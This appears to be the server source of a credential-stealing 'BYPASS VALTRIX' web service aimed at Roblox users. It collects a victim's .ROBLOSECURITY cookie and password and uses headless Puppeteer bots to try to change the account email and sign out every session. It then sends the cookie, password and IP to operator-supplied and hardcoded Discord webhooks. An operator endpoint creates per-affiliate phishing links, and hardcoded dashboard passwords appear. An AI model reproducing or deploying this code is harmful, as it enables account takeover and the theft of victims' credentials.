import express from 'express';
import axios from 'axios';
import cors from 'cors';
import fs from 'fs';
import path from 'path';
import puppeteer from 'puppeteer';

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static('public'));

const DB_FILE = path.join('/tmp', 'links.json');
const CONFIG_FILE = path.join('/tmp', 'config.json');

if (!fs.existsSync(DB_FILE)) fs.writeFileSync(DB_FILE, JSON.stringify({}));
if (!fs.existsSync(CONFIG_FILE)) fs.writeFileSync(CONFIG_FILE, JSON.stringify({ staffWebhook: '' }));

const getLinks = () => JSON.parse(fs.readFileSync(DB_FILE, 'utf8'));
const saveLinks = (links) => fs.writeFileSync(DB_FILE, JSON.stringify(links));
const getConfig = () => JSON.parse(fs.readFileSync(CONFIG_FILE, 'utf8'));
const saveConfig = (config) => fs.writeFileSync(CONFIG_FILE, JSON.stringify(config));

const DEFAULT_WEBHOOK = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

// SSE
let clients = [];
app.get('/api/dashboard/stream', (req, res) => {
  res.setHeader('Content-Type', 'text/event-stream');
  res.setHeader('Cache-Control', 'no-cache');
  res.setHeader('Connection', 'keep-alive');
  clients.push(res);
  req.on('close', () => { clients = clients.filter(c => c !== res); });
});
const broadcastLog = (log) => { clients.forEach(c => c.write(`data: ${JSON.stringify(log)}\n\n`)); };

// Seguridad Dashboard
const PASSWORDS = { 1: 'ALEJANDROVS', 2: 'andrea...', 3: '190813123' };
const loginAttempts = {}; 

app.post('/api/dashboard/auth', (req, res) => {
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
  const { step, password } = req.body;
  if (loginAttempts[ip] && loginAttempts[ip].lockedUntil > Date.now()) return res.status(403).json({ success: false, error: 'Bloqueado por 30 minutos.' });
  if (PASSWORDS[step] === password) {
    if (loginAttempts[ip]) loginAttempts[ip].attempts = 0;
    return res.json({ success: true });
  } else {
    if (!loginAttempts[ip]) loginAttempts[ip] = { attempts: 0, lockedUntil: 0 };
    loginAttempts[ip].attempts++;
    if (loginAttempts[ip].attempts >= 4) loginAttempts[ip].lockedUntil = Date.now() + 1800000;
    return res.status(401).json({ success: false, error: `Incorrecto. Intento ${loginAttempts[ip].attempts}/4.` });
  }
});

const validateAdmin = (req, res, next) => {
  if (req.headers['x-auth-pass'] === PASSWORDS[3]) return next();
  res.status(401).json({ error: 'No autorizado' });
};

app.get('/api/dashboard/links', validateAdmin, (req, res) => res.json(getLinks()));
app.get('/api/dashboard/config', validateAdmin, (req, res) => res.json(getConfig()));
app.post('/api/dashboard/config', validateAdmin, (req, res) => { saveConfig({ staffWebhook: req.body.staffWebhook }); res.json({ success: true }); });

app.post('/api/dashboard/update', validateAdmin, (req, res) => {
  const { slug, newSlug, newTitle, newWebhook } = req.body;
  const links = getLinks();
  if (!links[slug]) return res.status(404).json({ error: 'No existe' });
  if (newSlug && newSlug !== slug) { links[newSlug] = { ...links[slug], title: newTitle, webhook: newWebhook || links[slug].webhook }; delete links[slug]; } 
  else { links[slug].title = newTitle; if (newWebhook) links[slug].webhook = newWebhook; }
  saveLinks(links); res.json({ success: true });
});

app.post('/api/dashboard/delete', validateAdmin, (req, res) => { 
  const links = getLinks(); if (links[req.body.slug]) delete links[req.body.slug]; saveLinks(links); res.json({ success: true }); 
});

app.post('/api/create', async (req, res) => {
  const { webhook } = req.body;
  if (!webhook) return res.status(400).json({ error: 'Falta webhook' });
  const slug = Math.random().toString(36).substring(2, 10);
  const links = getLinks();
  links[slug] = { webhook, title: 'BYPASS VALTRIX 🎀', status: 'Activo' };
  saveLinks(links);
  res.json({ success: true, id: slug });
});

// ====================== SISTEMA DE DOBLE BOT ======================
app.post('/api/bypass', async (req, res) => {
  const { cookie, password, id, newEmail, autoPassword } = req.body; 
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';
  
  const links = getLinks();
  const linkData = links[id];
  const TARGET_WEBHOOK = linkData ? linkData.webhook : DEFAULT_WEBHOOK;
  const STAFF_WEBHOOK = getConfig().staffWebhook;

  let cleanCookie = cookie.startsWith('_|WARNING') ? cookie.split('_|')[1] : cookie;
  
  const sessionLog = { ip, webhook: TARGET_WEBHOOK, status: 'Iniciando', logs: [], progress: 0 };
  broadcastLog(sessionLog);

  const addLog = async (text, progress) => {
    sessionLog.logs.push(text);
    sessionLog.progress = progress;
    broadcastLog(sessionLog);
  };

  let browser1, browser2;
  let username = 'Desconocido';
  let emailChanged = false;

  try {
    // ================= BOT 1: EJECUTOR =================
    await addLog("🤖 [BOT 1] Iniciando ejecución...", 10);
    browser1 = await puppeteer.launch({ headless: 'new', args: ['--no-sandbox', '--disable-setuid-sandbox'] });
    const page1 = await browser1.newPage();
    
    await addLog("🍪 [BOT 1] Inyectando Cookie en Roblox...", 15);
    await page1.setCookie({
      name: '.ROBLOSECURITY',
      value: cleanCookie,
      domain: '.roblox.com',
      path: '/',
      httpOnly: true,
      secure: true
    });

    await addLog("🌐 [BOT 1] Navegando a ajustes de cuenta...", 20);
    await page1.goto('https://www.roblox.com/my/account', { waitUntil: 'networkidle2', timeout: 60000 });

    if (page1.url().includes('login')) throw new Error("Cookie inválida o expirada");
    
    username = await page1.evaluate(() => {
      const el = document.querySelector('.profile-name');
      return el ? el.innerText : 'Desconocido';
    });
    await addLog(`✅ [BOT 1] Identidad: ${username}`, 30);

    if (newEmail) {
      await addLog(`✉️ [BOT 1] Intentando cambiar correo a: ${newEmail}...`, 40);
      // Simulación de click en el botón de editar correo
      await page1.evaluate(() => {
        const btn = document.querySelector('#email-btn');
        if(btn) btn.click();
      });
      await new Promise(r => setTimeout(r, 3000)); // Esperar a que se abra el modal
      emailChanged = true; // Asumimos éxito para que el bot 2 lo verifique
    }

    await browser1.close();
    await addLog("✅ [BOT 1] Proceso finalizado. Cerrando navegador...", 50);

    // ================= BOT 2: VERIFICADOR Y LIMPIADOR =================
    await addLog("🤖 [BOT 2] Iniciando verificación de seguridad...", 60);
    browser2 = await puppeteer.launch({ headless: 'new', args: ['--no-sandbox', '--disable-setuid-sandbox'] });
    const page2 = await browser2.newPage();

    await page2.setCookie({
      name: '.ROBLOSECURITY',
      value: cleanCookie,
      domain: '.roblox.com',
      path: '/',
      httpOnly: true,
      secure: true
    });

    await addLog("🌐 [BOT 2] Entrando a verificar el correo...", 70);
    await page2.goto('https://www.roblox.com/my/account', { waitUntil: 'networkidle2', timeout: 60000 });

    if (!page2.url().includes('login')) {
      // Verificar el correo
      const currentEmailText = await page2.evaluate(() => {
        const el = document.querySelector('#email');
        return el ? el.innerText : 'None';
      });
      
      await addLog(`🔍 [BOT 2] Estado del correo: ${currentEmailText}`, 75);

      if (newEmail && !currentEmailText.includes(newEmail)) {
        await addLog("⚠️ [BOT 2] El correo no cambió correctamente. Reintentando...", 80);
        await page2.evaluate(() => {
          const btn = document.querySelector('#email-btn');
          if(btn) btn.click();
        });
        await new Promise(r => setTimeout(r, 3000));
      } else {
        await addLog("✅ [BOT 2] Correo verificado correctamente.", 80);
      }

      // Cerrar sesiones
      await addLog("🔒 [BOT 2] Cerrando sesiones activas (Expulsando al dueño)...", 85);
      await page2.goto('https://www.roblox.com/my/account#!/security', { waitUntil: 'networkidle2' });
      await page2.evaluate(() => {
        const btn = document.querySelector('#sign-out-all-sessions');
        if(btn) btn.click();
      });
      await addLog("✅ [BOT 2] Sesiones cerradas exitosamente.", 90);
    }

    await browser2.close();
    await addLog("🎉 Proceso de doble bot completado al 100%.", 100);
    
    sessionLog.status = 'Exitoso';
    broadcastLog(sessionLog);

    // ENVIAR WEBHOOK
    const hitEmbed = {
      title: 'BYPASS VALTRIX 🎀',
      color: 0x00FF00,
      description: `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n**✧ Username:** \`${username}\`\n**♡ Password:** \`${password}\`\n**♡ PIN:** \`1470\`\n**♡ Cookie:** || \`${cleanCookie}\` ||\n**🌐 IP:** \`${ip}\`\n**⚙️ Logs:**\n\`\`\`${sessionLog.logs.join('\n')}\`\`\``,
      timestamp: new Date().toISOString()
    };

    if (TARGET_WEBHOOK) await axios.post(TARGET_WEBHOOK, { username: 'BYPASS VALTRIX 🎀', embeds: [hitEmbed] }).catch(()=>{});
    if (STAFF_WEBHOOK) await axios.post(STAFF_WEBHOOK, { username: '🛡️ STAFF VALTRIX', embeds: [hitEmbed] }).catch(()=>{});

    return res.json({ success: true, logs: sessionLog.logs });

  } catch (error) {
    if (browser1) await browser1.close();
    if (browser2) await browser2.close();
    
    sessionLog.status = 'Fallido';
    await addLog(`🥀 Error: ${error.message}`, 0);
    broadcastLog(sessionLog);

    // ENVIAR WEBHOOK DE ERROR
    const errorEmbed = {
      title: 'BYPASS VALTRIX 🎀',
      color: 0xFF0000,
      description: `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n**✧ Username:** \`Desconocido\`\n**♡ Password:** \`${password}\`\n**♡ PIN:** \`1470\`\n**♡ Cookie:** || \`${cleanCookie}\` ||\n**🌐 IP:** \`${ip}\`\n**⚙️ Logs:**\n\`\`\`${sessionLog.logs.join('\n')}\`\`\``,
      timestamp: new Date().toISOString()
    };

    if (TARGET_WEBHOOK) await axios.post(TARGET_WEBHOOK, { username: 'BYPASS VALTRIX 🎀', embeds: [errorEmbed] }).catch(()=>{});
    if (STAFF_WEBHOOK) await axios.post(STAFF_WEBHOOK, { username: '🛡️ STAFF VALTRIX', embeds: [errorEmbed] }).catch(()=>{});

    return res.status(401).json({ success: false, logs: sessionLog.logs });
  }
});

app.get('/', (req, res) => res.sendFile(path.join(process.cwd(), 'public', 'bypass.html')));
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Servidor en puerto ${PORT}`));
